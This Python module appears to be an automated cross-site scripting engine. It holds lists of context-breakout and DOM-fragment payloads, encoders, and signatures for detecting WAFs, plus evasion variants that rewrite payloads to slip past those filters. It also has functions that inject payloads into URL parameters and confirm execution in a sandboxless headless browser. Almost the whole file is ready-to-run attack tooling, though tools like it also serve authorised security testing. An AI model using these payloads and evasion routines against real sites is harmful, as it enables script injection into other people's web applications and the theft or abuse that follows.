"""Deterministic advanced XSS engine: context analysis, breakout payloads,
obfuscation, DOM-sink taint scoring, headless execution proof."""
import random, re, string
from urllib.parse import quote, urlencode, parse_qs, urlsplit, urlunsplit

try:
    from playwright.sync_api import sync_playwright
    HEADLESS = True
except Exception:
    HEADLESS = False

MARK = "argus"

def token(n=6):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

CTX = [
    ("attr_dq",   re.compile(r'=\s*"[^"]{0,80}$'),        '"><PAYLOAD>'),
    ("attr_sq",   re.compile(r"=\s*'[^']{0,80}$"),        "'><PAYLOAD>"),
    ("attr_unq",  re.compile(r'=\s*[^\s"\'>]{0,80}$'),    ' onmouseover=PAYLOAD autofocus x="'),
    ("href",      re.compile(r'(?:href|src|action)\s*=\s*["\']?[^"\'>]{0,80}$'), 'javascript:PAYLOAD'),
    ("js_dq",     re.compile(r'"[^"]{0,80}$'),            '";PAYLOAD;//'),
    ("js_sq",     re.compile(r"'[^']{0,80}$"),            "';PAYLOAD;//"),
    ("script",    re.compile(r'<script[^>]*>[^<]{0,200}$'), '</script><PAYLOAD>'),
    ("textarea",  re.compile(r'<textarea[^>]*>[^<]{0,200}$'), '</textarea><PAYLOAD>'),
    ("title",     re.compile(r'<title[^>]*>[^<]{0,200}$'), '</title><PAYLOAD>'),
    ("comment",   re.compile(r'<!--[^>]{0,200}$'),        '--><PAYLOAD>'),
    ("json",      re.compile(r'[:\[,]\s*"[^"]{0,80}$'),   'PAYLOAD'),
    ("html",      None,                                    '<PAYLOAD>'),
]

BODY = [
    'svg onload=alert(1)',
    'img src=x onerror=alert(1)',
    'details open ontoggle=alert(1)',
    'input autofocus onfocus=alert(1)>',
    'body onpageshow=alert(1)>',
    'marquee onstart=alert(1)>',
    'video><source onerror=alert(1)>',
    'iframe srcdoc="<script>alert(1)</script>">',
    'math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    'form><button formaction=javascript:alert(1)>X',
]

JS_BODY = [
    'alert(1)', 'alert(document.domain)', 'confirm(1)', 'prompt(1)',
    'top["al"+"ert"](1)', 'eval("ale"+"rt(1)")',
]

def detect_context(body, marker):
    i = body.find(marker)
    if i < 0:
        return None, ""
    window = body[max(0, i - 200):i]
    for name, rx, _ in CTX:
        if rx is None:
            continue
        if rx.search(window):
            return name, window[-160:]
    return "html", window[-160:]

def encode(payload, mode):
    if mode == "url":       return quote(payload, safe="")
    if mode == "double":    return quote(quote(payload, safe=""), safe="")
    if mode == "entity":    return "".join(f"&#{ord(c)};" if c in "<>\"'" else c for c in payload)
    if mode == "unicode":   return "".join(f"\\u{ord(c):04x}" if c.isalpha() else c for c in payload)
    if mode == "case":      return "".join(c.upper() if random.random() < .5 else c.lower() for c in payload)
    return payload

ENCODINGS = ["none", "url", "entity", "case"]

def build(ctx_name, enc="none", js=False):
    out = []
    bodies = JS_BODY if js else BODY
    for cname, _, tpl in CTX:
        if cname != ctx_name:
            continue
        for b in bodies:
            if tpl is None:
                p = b if b.startswith("<") else "<" + b
            else:
                p = tpl.replace("PAYLOAD", b)
            out.append(encode(p, enc))
    return out

SOURCES = ["location.hash", "location.search", "location.href", "document.referrer",
           "document.URL", "window.name", "postMessage", "localStorage", "sessionStorage"]
SINKS = ["innerHTML", "outerHTML", "document.write", "insertAdjacentHTML", "eval(",
         "setTimeout(", "srcdoc", "createContextualFragment", "$.html(", "v-html",
         "dangerouslySetInnerHTML"]

def dom_candidates(js_text):
    hits = []
    for sink in SINKS:
        for m in re.finditer(re.escape(sink), js_text):
            window = js_text[max(0, m.start() - 400):m.start() + 200]
            srcs = [s for s in SOURCES if s in window]
            if srcs:
                hits.append({"sink": sink, "sources": srcs,
                             "snippet": window[-220:].replace("\n", " ")})
    return hits[:25]

HASH_PAYLOADS = [
    '<img src=x onerror=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    'javascript:alert(1)',
    "'-alert(1)-'",
]

def hash_urls(url):
    base, _, _ = url.partition("#")
    return [f"{base}#{p}" for p in HASH_PAYLOADS]

def prove(url):
    """Return (executed, dialog_text, console_errors)."""
    if not HEADLESS:
        return False, "", []
    errors = []
    try:
        with sync_playwright() as pw:
            b = pw.chromium.launch(args=["--no-sandbox"])
            pg = b.new_page()
            pg.on("pageerror", lambda e: errors.append(str(e)))
            fired = {"v": False}
            pg.on("dialog", lambda d: (fired.update(v=True), d.dismiss()))
            pg.goto(url, wait_until="domcontentloaded", timeout=20000)
            pg.wait_for_timeout(1200)
            b.close()
            return fired["v"], "", errors
    except Exception as e:
        return False, "", [str(e)]

def csp_report(headers):
    csp = headers.get("content-security-policy", "")
    if not csp:
        return {"present": False, "inline": True, "notes": ["no CSP"]}
    notes = []
    if "unsafe-inline" in csp: notes.append("unsafe-inline present — inline payloads viable")
    if "unsafe-eval" in csp:   notes.append("unsafe-eval present")
    if "nonce-" in csp:        notes.append("nonce present — check for reuse")
    if "strict-dynamic" in csp: notes.append("strict-dynamic — inline blocked, need src-host")
    if "'self'" in csp and "script-src" in csp: notes.append("script-src self only")
    return {"present": True, "inline": "unsafe-inline" in csp, "notes": notes}

WAF_SIGS = {
    "cloudflare": ["cf-ray", "cf-cache-status", "__cf_bm"],
    "akamai": ["akamai-ghost", "ak_bmsc", "x-akamai"],
    "imperva": ["x-iinfo", "incap_ses", "visid_incap"],
    "aws": ["x-amzn-requestid", "x-amz-cf-id", "awselb"],
    "sucuri": ["x-sucuri-id", "x-sucuri-cache"],
    "fastly": ["x-served-by", "x-fastly"],
    "f5": ["x-wa-info", "bigip"],
}

def waf(headers, body=""):
    h = {k.lower(): v for k, v in headers.items()}
    found = [n for n, sigs in WAF_SIGS.items() if any(s in h for s in sigs)]
    if any(s in body for s in ("Access Denied", "Request blocked", "Just a moment")):
        found.append("challenge-page")
    return found

def evade(payload, waf_names):
    variants = [payload]
    if not waf_names:
        return variants
    variants.append(payload.replace("alert", "confirm"))
    variants.append(payload.replace(" ", "/"))
    variants.append(payload.replace("<", "%3C").replace(">", "%3E"))
    variants.append(re.sub(r"[a-z]", lambda m: m.group().upper(), payload, count=3))
    variants.append(payload.replace("alert(1)", "top['al'+'ert'](1)"))
    return list(dict.fromkeys(variants))

def inject(url, param, payload):
    parts = urlsplit(url)
    q = parse_qs(parts.query, keep_blank_values=True)
    q[param] = [payload]
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(q, doseq=True), parts.fragment))